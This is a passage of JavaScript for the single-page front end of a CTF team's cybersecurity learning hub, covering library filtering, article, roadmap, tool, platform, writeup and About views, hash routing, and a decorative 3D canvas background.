  qInput.addEventListener("input", () => { F.q = qInput.value; renderList(); });

  const catSel = el("select", { "aria-label": "Category" });
  catSel.append(el("option", { value: "" }, "All categories"));
  CATEGORIES.forEach(c => catSel.append(el("option", { value: c.id }, c.name)));
  catSel.value = F.cat;

  const subSel = el("select", { "aria-label": "Subcategory" });
  function fillSubs(){
    clear(subSel);
    subSel.append(el("option", { value: "" }, "All subcategories"));
    const list = F.cat ? (CAT_BY_ID[F.cat]?.subs || []) : [...SUBCATS];
    list.forEach(s => subSel.append(el("option", { value: s }, s)));
    subSel.value = F.sub;
  }
  fillSubs();
  catSel.addEventListener("change", () => { F.cat = catSel.value; F.sub = ""; fillSubs(); renderList(); });
  subSel.addEventListener("change", () => { F.sub = subSel.value; renderList(); });

  const diffSel = el("select", { "aria-label": "Difficulty" });
  diffSel.append(el("option", { value: "" }, "All difficulties"));
  DIFFS.forEach(d => diffSel.append(el("option", { value: d }, d)));
  diffSel.value = F.diff;
  diffSel.addEventListener("change", () => { F.diff = diffSel.value; renderList(); });

  const typeSel = el("select", { "aria-label": "Type" });
  typeSel.append(el("option", { value: "" }, "All types"));
  TYPES.forEach(t => typeSel.append(el("option", { value: t }, t)));
  typeSel.value = F.type;
  typeSel.addEventListener("change", () => { F.type = typeSel.value; renderList(); });

  const originSel = el("select", { "aria-label": "Origin" });
  originSel.append(el("option", { value: "" }, "All origins"));
  ORIGINS.forEach(o => originSel.append(el("option", { value: o }, o)));
  originSel.value = F.origin;
  originSel.addEventListener("change", () => { F.origin = originSel.value; renderList(); });

  const bmBox = el("input", { type: "checkbox" });
  bmBox.checked = F.bm;
  bmBox.addEventListener("change", () => { F.bm = bmBox.checked; renderList(); });
  const bmLabel = el("label", { class: "full" }, el("span", null, "Bookmarked only"), bmBox);

  const count = el("p", { class: "count" });
  const grid = el("div", { class: "grid" });
  const empty = el("div", { class: "empty", style: "display:none" },
    "Nothing matches those filters. ",
    el("button", { class: "btn", type: "button", onclick: () => resetFilters() }, "Clear filters"));
  const reset = el("button", { class: "btn", type: "button", onclick: () => resetFilters() }, "Reset filters");

  function resetFilters(){
    Object.assign(F, { q: "", cat: "", sub: "", diff: "", type: "", origin: "", bm: false });
    viewLibrary();
  }

  function renderList(){
    clear(grid);
    const words = F.q.trim().toLowerCase().split(/\s+/).filter(Boolean);
    const list = RESOURCES.filter(r => {
      if (F.cat && r.cat !== F.cat) return false;
      if (F.sub && r.sub !== F.sub) return false;
      if (F.diff && r.diff !== F.diff) return false;
      if (F.type && r.type !== F.type) return false;
      if (F.origin && r.origin !== F.origin) return false;
      if (F.bm && !BM.has(r.id)) return false;
      if (words.length){
        const hay = (r.title + " " + r.desc + " " + (r.tags || []).join(" ") + " " + r.sub).toLowerCase();
        if (!words.every(w => hay.includes(w))) return false;
      }
      return true;
    });
    count.textContent = list.length + (list.length === 1 ? " resource" : " resources");
    if (!list.length){ empty.style.display = ""; return; }
    empty.style.display = "none";
    list.forEach(r => grid.append(resCard(r)));
  }
  renderList();

  const toolbar = el("div", { class: "toolbar" },
    qInput,
    el("div", null, el("label", { class: "lbl", for: "f-cat" }, "Category"), catSel),
    el("div", null, el("label", { class: "lbl", for: "f-sub" }, "Subcategory"), subSel),
    el("div", null, el("label", { class: "lbl", for: "f-diff" }, "Difficulty"), diffSel),
    el("div", null, el("label", { class: "lbl", for: "f-type" }, "Type"), typeSel),
    el("div", null, el("label", { class: "lbl", for: "f-origin" }, "Origin"), originSel),
    el("div", { class: "full" }, el("label", { class: "lbl", style: "margin:0" }, " "), bmLabel, reset));
  catSel.id = "f-cat"; subSel.id = "f-sub"; diffSel.id = "f-diff"; typeSel.id = "f-type"; originSel.id = "f-origin";

  main.append(
    el("div", { class: "wrap" },
      el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), "Library"),
      el("div", { class: "sec-h" }, el("h2", null, "Library")),
      toolbar, count, grid, empty));
}

/* ---- ARTICLE ---- */
function viewArticle(id){
  const main = document.getElementById("main");
  clear(main);
  const r = RES_BY_ID[id];
  if (!r){
    main.append(el("div", { class: "wrap" }, el("p", { class: "empty" }, "Article not found. ", el("a", { href: "#/library" }, "Back to library"))));
    return;
  }
  const toc = el("div", { class: "toc" });
  toc.append(el("b", null, "ON THIS PAGE"));
  const bodyWrap = renderBody(r.body || "");
  bodyWrap.querySelectorAll("h2, h3").forEach((h, idx) => {
    const hid = "h-" + idx;
    h.id = hid;
    toc.append(el("button", { type: "button", onclick: () => {
      const t = document.getElementById(hid);
      if (t) t.scrollIntoView({ behavior: "smooth", block: "start" });
    } }, h.textContent));
  });

    const creditLine = r.credit ? el("p", { class: "meta" },
    "Credit: ",
    (r.creditUrl && safeUrl(r.creditUrl))
      ? el("a", { href: safeUrl(r.creditUrl), target: "_blank", rel: "noopener noreferrer" }, r.credit + " ↗")
      : r.credit
  ) : null;

  const header = el("div", null,
    el("div", { class: "badges" }, badge(r.diff, r.diff), badge(r.type), r.origin ? badge(r.origin, "org") : null),
    el("h1", { style: "margin-top:12px;font-size:2rem" }, r.title),
    el("p", { class: "lead" }, r.desc),
    el("p", { class: "meta" }, catName(r.cat) + " · " + r.sub + (r.event ? " · " + r.event : "") + (r.date ? " · " + r.date : "")),
    creditLine);

  const bmBtn = el("button", {
    class: "btn", type: "button",
    "aria-pressed": BM.has(r.id) ? "true" : "false",
    onclick: () => { toggleBM(r.id); bmBtn.textContent = BM.has(r.id) ? "★ Saved" : "☆ Save"; }
  }, BM.has(r.id) ? "★ Saved" : "☆ Save");

  const metaBoxes = [];
  if (r.objectives && r.objectives.length)
    metaBoxes.push(el("div", { class: "box" }, el("h3", null, "Learning objectives"), el("ul", null, r.objectives.map(o => el("li", null, inlineLine(o))))));
  if (r.prereqs && r.prereqs.length)
    metaBoxes.push(el("div", { class: "box" }, el("h3", null, "Prerequisites"), el("ul", null, r.prereqs.map(p => el("li", null, inlineLine(p))))));

  let refsBox = null;
  if (r.refs && r.refs.length){
    refsBox = el("div", { class: "box" }, el("h3", null, "References"),
      el("ul", null, r.refs.map(ref => {
        const url = safeUrl(ref.u);
        const li = el("li", null);
        if (url) li.append(el("a", { href: url, target: "_blank", rel: "noopener noreferrer" }, ref.t + " ↗"));
        else li.append(el("span", { class: "unv" }, ref.t), " ", el("span", { class: "unv" }, "UNVERIFIED"));
        if (ref.k) li.append(el("span", { class: "meta", style: "margin-left:8px" }, "(" + ref.k + ")"));
        return li;
      })));
  }

  let relatedBox = null;
  if (r.related && r.related.length){
    const items = r.related.map(id => RES_BY_ID[id]).filter(Boolean);
    if (items.length)
      relatedBox = el("div", { class: "box" }, el("h3", null, "Related"),
        el("ul", null, items.map(x => el("li", null, el("a", { href: "#/library/" + x.id }, x.title)))));
  }

  const prose = el("div", { class: "art" },
    el("div", null,
      el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), el("a", { href: "#/library" }, "Library"), el("span", null, "›"), r.title),
      header,
      el("div", { style: "margin:16px 0" }, bmBtn),
      metaBoxes, bodyWrap, refsBox, relatedBox),
    toc);
  main.append(el("div", { class: "wrap" }, prose));
}

/* ---- ROADMAPS ---- */
function viewPaths(){
  const main = document.getElementById("main");
  clear(main);
  const wrap = el("div", { class: "wrap" });
  wrap.append(el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), "Roadmaps"));
  wrap.append(el("div", { class: "sec-h" }, el("h2", null, "Roadmaps")));
  ROADMAPS.forEach(rm => {
    const d = el("details", { class: "rm" }, el("summary", null, rm.title));
    d.append(el("p", null, rm.summary));
    if (rm.prereq && rm.prereq.length)
      d.append(el("div", { class: "box" }, el("h3", null, "Prerequisites"), el("ul", null, rm.prereq.map(p => el("li", null, p)))));
    if (rm.res && rm.res.length){
      d.append(el("div", { class: "box" }, el("h3", null, "Related library articles"),
        el("ul", null, rm.res.map(id => {
          const r = RES_BY_ID[id];
          return el("li", null, r ? el("a", { href: "#/library/" + r.id }, r.title) : el("span", { class: "unv" }, id));
        }))));
    }
    if (rm.budget)
      d.append(el("div", { class: "box budget" },
        el("h3", null, "Budget"),
        el("p", null, rm.budget.note),
        el("p", { class: "budget-total" }, rm.budget.total)));
    rm.stages.forEach(st => {
      d.append(el("h3", { class: "part-h" }, st.lvl));
      d.append(el("ul", null, st.topics.map(t => el("li", null, t))));
      if (st.goals && st.goals.length)
        d.append(el("div", { class: "box" }, el("h3", null, "Goals"), el("ul", null, st.goals.map(g => el("li", null, g)))));
      if (st.labs && st.labs.length)
        d.append(el("div", { class: "box" }, el("h3", null, "Labs"), el("ul", null, st.labs.map(l => el("li", null, l)))));
      if (st.resources && st.resources.length){
        d.append(el("div", { class: "box res-box" },
          el("h3", null, "Resources needed for this part"),
          el("div", { class: "reslist" }, st.resources.map(r => {
            const href = safeUrl(r.url);
            return el("div", { class: "resrow" },
              el("div", { class: "resname" },
                href ? el("a", { href, target: "_blank", rel: "noopener noreferrer" }, r.name) : el("span", null, r.name),
                r.note ? el("div", { class: "resnote" }, r.note) : null),
              el("div", { class: "rescost" }, r.cost));
          }))));
      }
    });
    if (rm.milestones && rm.milestones.length)
      d.append(el("div", { class: "box" }, el("h3", null, "Milestones"), el("ul", null, rm.milestones.map(m => el("li", null, m)))));
    wrap.append(d);
  });
  main.append(wrap);
}

/* ---- TOOLS ---- */
function viewTools(){
  const main = document.getElementById("main");
  clear(main);
  const wrap = el("div", { class: "wrap" });
  wrap.append(el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), "Tools"));
  wrap.append(el("div", { class: "sec-h" }, el("h2", null, "Tools")));
  const q = el("input", { type: "search", placeholder: "Search tools…", "aria-label": "Search tools" });
  const grid = el("div", { class: "grid" });
  function render(){
    const term = q.value.trim().toLowerCase();
    clear(grid);
    TOOLS.filter(t => !term || (t.name + " " + t.cat + " " + t.d + " " + t.p).toLowerCase().includes(term)).forEach(t => {
      const site = safeUrl(t.site), docs = safeUrl(t.docs), gh = safeUrl(t.gh);
      const links = el("div", { class: "links" });
      if (site) links.append(el("a", { href: site, target: "_blank", rel: "noopener noreferrer" }, "Official site ↗"));
      if (docs) links.append(el("a", { href: docs, target: "_blank", rel: "noopener noreferrer" }, "Docs ↗"));
      if (gh) links.append(el("a", { href: gh, target: "_blank", rel: "noopener noreferrer" }, "GitHub ↗"));
      grid.append(el("article", { class: "card" },
        el("div", { class: "badges" }, badge(t.cat), badge(t.diff, t.diff)),
        el("h3", null, t.name),
        el("p", null, t.d),
        el("p", { class: "meta" }, t.p),
        links));
    });
  }
  q.addEventListener("input", render);
  render();
  wrap.append(el("div", { class: "toolbar" }, q), grid);
  main.append(wrap);
}

/* ---- PLATFORMS ---- */
function viewPlatforms(){
  const main = document.getElementById("main");
  clear(main);
  const wrap = el("div", { class: "wrap" });
  wrap.append(el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), "Platforms"));
  wrap.append(el("div", { class: "sec-h" }, el("h2", null, "Practice Platforms")));
  wrap.append(el("div", { class: "banner" }, "Authorized environments only — never test systems you do not own or have permission to test."));
  const grid = el("div", { class: "grid" });
  PLATFORMS.slice().sort((a, b) => a.o - b.o).forEach(p => {
    const url = safeUrl(p.url);
    const link = url ? el("a", { href: url, target: "_blank", rel: "noopener noreferrer" }, "Visit ↗") : el("span", { class: "unv" }, "UNVERIFIED");
    grid.append(el("article", { class: "card" },
      el("div", { class: "badges" }, badge(p.cost, "org")),
      el("h3", null, p.name),
      el("p", { class: "meta" }, p.cats),
      el("p", null, p.d),
      el("div", { class: "meta" }, "Beginner-friendly: " + p.beg),
      el("div", { class: "links" }, link)));
  });
  wrap.append(grid);
  main.append(wrap);
}

/* ---- WRITEUPS ---- */
const WF = { q: "", cat: "", sub: "", diff: "", event: "" };

function viewWriteups(){
  const main = document.getElementById("main");
  clear(main);
  const wrap = el("div", { class: "wrap" });
  wrap.append(el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), "Writeups"));
  wrap.append(el("div", { class: "sec-h" }, el("h2", null, "Writeups")));

  const source = RESOURCES.filter(r => r.type === "Writeup");

  const qInput = el("input", { type: "search", class: "q", placeholder: "Search title, description, tags…", value: WF.q, "aria-label": "Search writeups" });
  qInput.addEventListener("input", () => { WF.q = qInput.value; renderList(); });

  const catSel = el("select", { "aria-label": "Category" });
  catSel.append(el("option", { value: "" }, "All categories"));
  [...new Set(source.map(r => r.cat))].forEach(c => catSel.append(el("option", { value: c }, catName(c))));
  catSel.value = WF.cat;

  const subSel = el("select", { "aria-label": "Subcategory" });
  function fillSubs(){
    clear(subSel);
    subSel.append(el("option", { value: "" }, "All subcategories"));
    const list = [...new Set(source.filter(r => !WF.cat || r.cat === WF.cat).map(r => r.sub))];
    list.forEach(s => subSel.append(el("option", { value: s }, s)));
    subSel.value = WF.sub;
  }
  fillSubs();
  catSel.addEventListener("change", () => { WF.cat = catSel.value; WF.sub = ""; fillSubs(); renderList(); });
  subSel.addEventListener("change", () => { WF.sub = subSel.value; renderList(); });

  const diffSel = el("select", { "aria-label": "Difficulty" });
  diffSel.append(el("option", { value: "" }, "All difficulties"));
  DIFFS.forEach(d => diffSel.append(el("option", { value: d }, d)));
  diffSel.value = WF.diff;
  diffSel.addEventListener("change", () => { WF.diff = diffSel.value; renderList(); });

  const eventSel = el("select", { "aria-label": "CTF / event" });
  eventSel.append(el("option", { value: "" }, "All events"));
  [...new Set(source.map(r => r.event).filter(Boolean))].sort().forEach(ev => eventSel.append(el("option", { value: ev }, ev)));
  eventSel.value = WF.event;
  eventSel.addEventListener("change", () => { WF.event = eventSel.value; renderList(); });

  const count = el("p", { class: "count" });
  const grid = el("div", { class: "grid" });
  const empty = el("div", { class: "empty", style: "display:none" },
    "Nothing matches those filters. ",
    el("button", { class: "btn", type: "button", onclick: () => resetFilters() }, "Clear filters"));
  const reset = el("button", { class: "btn", type: "button", onclick: () => resetFilters() }, "Reset filters");

  function resetFilters(){
    Object.assign(WF, { q: "", cat: "", sub: "", diff: "", event: "" });
    viewWriteups();
  }

  function renderList(){
    clear(grid);
    const words = WF.q.trim().toLowerCase().split(/\s+/).filter(Boolean);
    const list = source.filter(r => {
      if (WF.cat && r.cat !== WF.cat) return false;
      if (WF.sub && r.sub !== WF.sub) return false;
      if (WF.diff && r.diff !== WF.diff) return false;
      if (WF.event && r.event !== WF.event) return false;
      if (words.length){
        const hay = (r.title + " " + r.desc + " " + (r.tags || []).join(" ") + " " + r.sub + " " + (r.event || "")).toLowerCase();
        if (!words.every(w => hay.includes(w))) return false;
      }
      return true;
    });
    count.textContent = list.length + (list.length === 1 ? " writeup" : " writeups");
    if (!list.length){ empty.style.display = ""; return; }
    empty.style.display = "none";
    list.forEach(r => grid.append(resCard(r)));
  }
  renderList();

  const toolbar = el("div", { class: "toolbar" },
    qInput,
    el("div", null, el("label", { class: "lbl" }, "Category"), catSel),
    el("div", null, el("label", { class: "lbl" }, "Subcategory"), subSel),
    el("div", null, el("label", { class: "lbl" }, "Difficulty"), diffSel),
    el("div", null, el("label", { class: "lbl" }, "CTF / event"), eventSel),
    el("div", { class: "full" }, reset));

  wrap.append(toolbar, count, grid, empty);
  main.append(wrap);
}

/* ---- CHEATSHEETS ---- */
function viewCheatsheets(){
  const main = document.getElementById("main");
  clear(main);
  const wrap = el("div", { class: "wrap" });
  wrap.append(el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), "Cheatsheets"));
  wrap.append(el("div", { class: "sec-h" }, el("h2", null, "Cheatsheets")));
  const grid = el("div", { class: "grid" });
  RESOURCES.filter(r => r.type === "Cheatsheet").forEach(r => grid.append(resCard(r)));
  if (!grid.children.length) grid.append(el("div", { class: "empty" }, "No cheatsheets yet."));
  wrap.append(grid);
  main.append(wrap);
}

/* ---- ABOUT ---- */
function viewAbout(){
  const main = document.getElementById("main");
  clear(main);
  const wrap = el("div", { class: "wrap" });
  wrap.append(el("p", { class: "crumbs" }, el("a", { href: "#/" }, "Home"), el("span", null, "›"), "About"));
  wrap.append(el("div", { class: "sec-h" }, el("h2", null, "About SHADOW STRIKE")));
  wrap.append(el("div", { class: "prose" },
    el("p", null, "SHADOW STRIKE is a CTF team. This site is the resource hub we built for the team and the wider community — a structured, searchable library for learning cyber security, bug bounty hunting and every major CTF discipline."),
    el("p", null, "Content is organized by category, subcategory, difficulty, type and provenance (origin). Every guide states prerequisites, how a technique works, how to detect it, how to defend against it, and where to practise legally."),
    el("h2", null, "Content policy"),
    el("ul", null,
      el("li", null, "Only publish writeups for events whose rules allow it, and never for a challenge that is still live."),
      el("li", null, "Never publish real personal data discovered during OSINT or forensics work."),
      el("li", null, "External links are listed for reference and are not machine-verified; confirm pricing and availability on the official site.")),
    el("h2", null, "Team"),
    el("p", null, "SHADOW STRIKE was founded by Nazmus Sadik Nafi."),
    el("ul", null,
      el("li", null, "Facebook: ", el("a", { href: "https://www.facebook.com/profile.php?id=61597476800143", target: "_blank", rel: "noopener noreferrer" }, "SHADOW STRIKE on Facebook")),
      el("li", null, "Email: ", el("a", { href: "mailto:shadowstrikebd2026@gmail.com" }, "shadowstrikebd2026@gmail.com")))));
  main.append(wrap);
}

/* ---- router ---- */
function rerender(){ route(); }
function route(){
  const hash = location.hash.replace(/^#\/?/, "");
  const parts = hash.split("/").filter(Boolean);
  const name = parts[0] || "home";
  const main = document.getElementById("main");
  document.body.dataset.view = name;
  switch (name){
    case "home": viewHome(); break;
    case "library": if (parts[1]) viewArticle(parts[1]); else viewLibrary(); break;
    case "paths": viewPaths(); break;
    case "tools": viewTools(); break;
    case "platforms": viewPlatforms(); break;
    case "writeups": viewWriteups(); break;
    case "cheatsheets": viewCheatsheets(); break;
    case "about": viewAbout(); break;
    default:
      clear(main);
      main.append(el("div", { class: "wrap" }, el("p", { class: "empty" }, "Page not found. ", el("a", { href: "#/" }, "Go home"))));
  }
  document.querySelectorAll("nav.main a").forEach(a => {
    if (a.dataset.nav === name) a.setAttribute("aria-current", "page");
    else a.removeAttribute("aria-current");
  });
  if (main) main.focus({ preventScroll: true });
  const nav = document.getElementById("nav");
  if (nav) nav.classList.remove("open");
  const mb = document.getElementById("menu-btn");
  if (mb) mb.setAttribute("aria-expanded", "false");
}

/* ---- global UI wiring ---- */
document.getElementById("skip").addEventListener("click", () => { location.hash = "#/library"; });
document.getElementById("menu-btn").addEventListener("click", e => {
  const nav = document.getElementById("nav");
  const open = nav.classList.toggle("open");
  e.currentTarget.setAttribute("aria-expanded", open ? "true" : "false");
});
window.addEventListener("hashchange", route);
window.addEventListener("scroll", () => {
  const bar = document.getElementById("progress");
  const doc = document.documentElement;
  const max = doc.scrollHeight - doc.clientHeight;
  bar.style.width = (max > 0 ? (doc.scrollTop / max) * 100 : 0) + "%";
}, { passive: true });

/* keyboard shortcuts */
document.addEventListener("keydown", e => {
  if (e.key === "/" && !/input|textarea|select/i.test(document.activeElement.tagName)){
    e.preventDefault();
    const q = document.querySelector("#main input[type=search]");
    if (q) q.focus(); else location.hash = "#/library";
  }
  if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === "k"){
    e.preventDefault();
    const q = document.querySelector("#main input[type=search]");
    if (q) q.focus(); else location.hash = "#/library";
  }
  if (e.key === "Escape"){
    const nav = document.getElementById("nav");
    if (nav) nav.classList.remove("open");
    const mb = document.getElementById("menu-btn");
    if (mb) mb.setAttribute("aria-expanded", "false");
  }
});

route();

/* ========================= 6b. 3D LAYER · JS (additive) ========================= */
/* Reuses globals from sections 4-5: el, resCard, route, F, CATEGORIES, RESOURCES, TOOLS,
   PLATFORMS, ROADMAPS, RES_BY_ID. Nothing in sections 1-5 is modified. */
(function(){
'use strict';
const $=(s,r)=>(r||document).querySelector(s);
const $$=(s,r)=>[...(r||document).querySelectorAll(s)];
const rnd=(a,b)=>a+Math.random()*(b-a);
const clamp=(v,a,b)=>Math.max(a,Math.min(b,v));
const mql=matchMedia('(prefers-reduced-motion: reduce)');
const still=()=>mql.matches;
const store={
  get(k,d){try{const v=localStorage.getItem(k);return v==null?d:JSON.parse(v);}catch{return d;}},
  set(k,v){try{localStorage.setItem(k,JSON.stringify(v));}catch{}}
};
let fxOn=store.get('ss_fx3d',null); if(fxOn===null) fxOn=!still();
const READ=new Set(store.get('ss_read',[]));
const saveRead=()=>store.set('ss_read',[...READ]);
const mouse={x:0,y:0,tx:0,ty:0};
addEventListener('pointermove',e=>{mouse.tx=(e.clientX/innerWidth-.5)*2;mouse.ty=(e.clientY/innerHeight-.5)*2;},{passive:true});

/* ---------- 1. 3D BACKGROUND (canvas, software perspective) ---------- */
const cv=document.createElement('canvas');cv.id='ss-bg';cv.setAttribute('aria-hidden','true');document.body.append(cv);
const ctx=cv.getContext('2d');
let W=0,H=0,OX=0,OY=0,CY=1,SY=0,CX=1,SX=0,tPrev=0,floorOff=0;
const FOV=650,ZC=1000;
function resize(){
  const dpr=Math.min(devicePixelRatio||1,1.5);
  W=innerWidth;H=innerHeight;cv.width=Math.round(W*dpr);cv.height=Math.round(H*dpr);
  ctx.setTransform(dpr,0,0,dpr,0,0);
}
const STARS=Array.from({length:matchMedia('(max-width:860px)').matches?70:140},()=>({x:rnd(-1600,1600),y:rnd(-1000,1000),z:rnd(150,2000),c:Math.random()<.18}));
function rot(x,y,z){ // camera yaw/pitch about (0,0,ZC)
  z-=ZC;
  const x1=x*CY+z*SY, z1=-x*SY+z*CY;
  const y1=y*CX-z1*SX, z2=y*SX+z1*CX;
  return [x1,y1,z2+ZC];
}
function seg(a,b){ // near-plane clipped line segment (already rotated points)
  const N=40;
  if(a[2]<N&&b[2]<N) return;
  if(a[2]<N){const k=(N-a[2])/(b[2]-a[2]);a=[a[0]+(b[0]-a[0])*k,a[1]+(b[1]-a[1])*k,N];}
  else if(b[2]<N){const k=(N-b[2])/(a[2]-b[2]);b=[b[0]+(a[0]-b[0])*k,b[1]+(a[1]-b[1])*k,N];}
  const s1=FOV/a[2],s2=FOV/b[2];
  ctx.moveTo(OX+a[0]*s1,OY+a[1]*s1);ctx.lineTo(OX+b[0]*s2,OY+b[1]*s2);
}
function prism(cx,cy,cz,R,Hh,ang,tilt,col){
  const ct=Math.cos(tilt),st=Math.sin(tilt),v=[];
  for(let i=0;i<6;i++){
    const a=ang+i*Math.PI/3,x=Math.cos(a)*R,z=Math.sin(a)*R;
    for(const y of [-Hh,Hh]){v.push(rot(x+cx,y*ct-z*st+cy,y*st+z*ct+cz));}
  }
  ctx.strokeStyle=col;ctx.lineWidth=1.2;ctx.beginPath();
  for(let i=0;i<6;i++){const j=(i+1)%6;seg(v[2*i],v[2*j]);seg(v[2*i+1],v[2*j+1]);seg(v[2*i],v[2*i+1]);}
  ctx.stroke();
}
function drawBg(t){
  let dt=t-tPrev;if(!(dt>0))dt=16;dt=Math.min(dt,50);tPrev=t;
  const calm=still();
  mouse.x+=(mouse.tx-mouse.x)*.05;mouse.y+=(mouse.ty-mouse.y)*.05;
  const yaw=calm?0:mouse.x*.18,pitch=calm?0:-mouse.y*.07;
  CY=Math.cos(yaw);SY=Math.sin(yaw);CX=Math.cos(pitch);SX=Math.sin(pitch);
  OX=W/2;OY=H*.42;
  ctx.clearRect(0,0,W,H);

  // neon floor grid
  const FY=380;
  if(!calm) floorOff=(floorOff+dt*.08)%200;
  ctx.lineWidth=1;
  ctx.strokeStyle='rgba(200,25,46,.16)';ctx.beginPath();
  for(let x=-3000;x<=3000;x+=300) seg(rot(x,FY,60),rot(x,FY,2700));
  ctx.stroke();
  for(let k=0;k<14;k++){
    const z=100+k*200-floorOff;
    ctx.strokeStyle='rgba(214,214,214,'+(Math.max(0,1-z/2700)*.22).toFixed(3)+')';
    ctx.beginPath();seg(rot(-3000,FY,z),rot(3000,FY,z));ctx.stroke();
  }

  // stars
  for(const s of STARS){
    if(!calm){s.z-=dt*.12;if(s.z<60){s.z=2000;s.x=rnd(-1600,1600);s.y=rnd(-1000,1000);}}
    const r=rot(s.x,s.y,s.z);if(r[2]<40)continue;
    const k=FOV/r[2],x=OX+r[0]*k,y=OY+r[1]*k;
    if(x<-10||x>W+10||y<-10||y>H+10)continue;
    const a=Math.min(1,(2200-r[2])/1400)*.9;
    ctx.fillStyle=s.c?'rgba(229,71,90,'+a.toFixed(2)+')':'rgba(214,214,214,'+(a*.8).toFixed(2)+')';
    const z=Math.min(3,.5+k*1.1);ctx.fillRect(x,y,z,z);
  }

  // rotating hex prisms
  const ang=calm?.6:t*.00035,big=W>860;
  prism(big?640:0,big?-120:-300,1150,260,110,ang,.35,'rgba(214,214,214,.30)');
  prism(big?640:0,big?-120:-300,1150,140,60,-ang*1.6,.35,'rgba(229,71,90,.5)');
}
addEventListener('resize',()=>{resize();if(fxOn&&still())drawBg(0);});
resize();

/* ---------- 2. 3D LAYERED LOGO ---------- */
let logoSt=null;
function applyLogo(){if(logoSt)logoSt.stack.style.transform='rotateX('+logoSt.rx+'deg) rotateY('+logoSt.ry+'deg)';}
function buildLogo(){
  const art=$('#main .hero-art');if(!art||$('.logo3d-wrap',art))return;
  const NS='http://www.w3.org/2000/svg',L=9;
  const stack=el('div',{class:'logo3d'});
  for(let i=0;i<L;i++){
    const svg=document.createElementNS(NS,'svg');svg.setAttribute('viewBox','0 0 100 100');svg.setAttribute('aria-hidden','true');
    const use=document.createElementNS(NS,'use');use.setAttribute('href','#ss-logo');svg.append(use);
    svg.style.transform='translateZ('+((i-(L-1)/2)*10)+'px)';
    svg.style.opacity=(i===0||i===L-1)?'1':'.28';
    stack.append(svg);
  }
  const wrap=el('div',{class:'logo3d-wrap',role:'img','aria-label':'3D SHADOW STRIKE logo. Drag to rotate.'},stack);
  art.append(wrap);
  const st=logoSt={stack,rx:-12,ry:25,vy:0,drag:false,lx:0,ly:0};
  wrap.addEventListener('pointerdown',e=>{st.drag=true;st.lx=e.clientX;st.ly=e.clientY;wrap.setPointerCapture(e.pointerId);});
  wrap.addEventListener('pointermove',e=>{
    if(!st.drag)return;
    const dx=e.clientX-st.lx,dy=e.clientY-st.ly;st.lx=e.clientX;st.ly=e.clientY;
    st.ry+=dx*.5;st.vy=dx*.5;st.rx=clamp(st.rx-dy*.4,-60,60);applyLogo();
  });
  const end=()=>{st.drag=false;};
  wrap.addEventListener('pointerup',end);wrap.addEventListener('pointercancel',end);
  applyLogo();
}
function tickLogo(){
  const s=logoSt;if(!s||!s.stack.isConnected){logoSt=null;return;}
  if(!s.drag){s.ry+=s.vy+.35;s.vy*=.95;s.rx+=(-12-s.rx)*.03;}
  applyLogo();
}
function tickHero(){
  const c=$('#main .hero>div:first-child');if(!c)return;
  c.style.transform='perspective(1100px) rotateY('+(mouse.x*3).toFixed(2)+'deg) rotateX('+(-mouse.y*2).toFixed(2)+'deg)';
}

/* ---------- 3. CARD / TILE TILT ---------- */
let tiltEl=null;
function untilt(c){c.style.transform='';c.classList.remove('tilting');}
document.addEventListener('pointermove',e=>{
  if(!fxOn||still()||e.pointerType==='touch')return;
  const c=e.target.closest?e.target.closest('.card,.tile'):null;
  if(tiltEl&&tiltEl!==c)untilt(tiltEl);
  if(!c){tiltEl=null;return;}
  tiltEl=c;
  const r=c.getBoundingClientRect(),px=(e.clientX-r.left)/r.width,py=(e.clientY-r.top)/r.height;
  c.style.transform='perspective(900px) rotateX('+((.5-py)*10).toFixed(2)+'deg) rotateY('+((px-.5)*12).toFixed(2)+'deg) translateZ(8px)';
  c.style.setProperty('--mx',(px*100).toFixed(1)+'%');c.style.setProperty('--my',(py*100).toFixed(1)+'%');
  c.classList.add('tilting');
},{passive:true});
document.addEventListener('pointerout',e=>{if(!e.relatedTarget&&tiltEl){untilt(tiltEl);tiltEl=null;}});

/* ---------- 4. HOME: 3D CATEGORY RING + TILES + FEATURED ---------- */
const STEP=360/CATEGORIES.length;
let ringSt=null;
function paintRing(s){
  s.ring.style.transform='translateZ('+(-s.R)+'px) rotateY('+s.angle+'deg)';
  s.faces.forEach((f,i)=>{
    const c=Math.cos((i*STEP+s.angle)*Math.PI/180);
    f.style.opacity=(.25+.75*((c+1)/2)).toFixed(2);
    f.classList.toggle('front',c>.93);
  });
}
function layoutRing(s){
  const small=innerWidth<520,fh=small?230:240;
  s.fw=small?190:230;
  s.R=Math.round(s.fw/2/Math.tan(Math.PI/CATEGORIES.length))+20;
  s.faces.forEach((f,i)=>{
    f.style.width=s.fw+'px';f.style.height=fh+'px';f.style.left=(-s.fw/2)+'px';
    f.style.transform='rotateY('+(i*STEP)+'deg) translateZ('+s.R+'px)';
  });
  s.stage.style.height=(fh+60)+'px';
  paintRing(s);
}
function ringGo(s,dir){
  const tgt=Math.round(s.angle/STEP)*STEP+dir*STEP;
  if(still()){s.angle=tgt;paintRing(s);}else s.target=tgt;
}
function ringSnap(s,i){
  const d=(((-i*STEP-s.angle)%360)+540)%360-180;
  if(still()){s.angle+=d;paintRing(s);}else s.target=s.angle+d;
}
function tickRing(dt){
  const s=ringSt;if(!s||!s.ring.isConnected){ringSt=null;return;}
  if(!s.drag){
    if(s.target!=null){s.angle+=(s.target-s.angle)*.14;if(Math.abs(s.target-s.angle)<.05){s.angle=s.target;s.target=null;}}
    else{s.angle+=s.vel;s.vel*=.94;if(Math.abs(s.vel)<.01)s.vel=0;if(!s.hover&&!s.vel)s.angle+=.1*dt/16;}
  }
  paintRing(s);
}
function openCat(id){
  Object.assign(F,{q:'',cat:id,sub:'',diff:'',type:'',origin:'',bm:false});
  if(location.hash==='#/library')route();else location.hash='#/library';
}
function countUp(node,to){
  const t=document.createTextNode('0');node.append(t);
  if(still()||to===0){t.nodeValue=String(to);return;}
  const t0=performance.now();
  (function f(now){
    const k=Math.min(1,(now-t0)/900);
